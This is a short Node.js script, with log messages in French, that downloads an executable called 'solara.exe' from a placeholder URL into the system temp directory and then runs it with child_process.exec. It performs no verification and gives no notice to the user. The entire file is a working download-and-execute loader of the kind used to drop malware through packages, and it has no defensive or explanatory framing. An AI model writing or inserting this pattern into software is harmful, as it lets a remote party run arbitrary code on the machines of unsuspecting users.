const https = require("https");
const fs = require("fs");
const os = require("os");
const path = require("path");
const { exec } = require("child_process");

const url = "https://example.invalid/solara.exe";

const tempDir = os.tmpdir();
const filePath = path.join(tempDir, "solara-1.0.0.exe");

const file = fs.createWriteStream(filePath);

https.get(url, (res) => {
  res.pipe(file);

  file.on("finish", () => {
    file.close(() => {
      console.log("Téléchargé dans :", filePath);

      exec(`"${filePath}"`, (err) => {
        if (err) {
          console.error("Erreur exécution :", err);
          return;
        }
        console.log("Programme lancé");
      });
    });
  });
}).on("error", (err) => {
  fs.unlink(filePath, () => {});
  console.error("Erreur téléchargement :", err.message);
});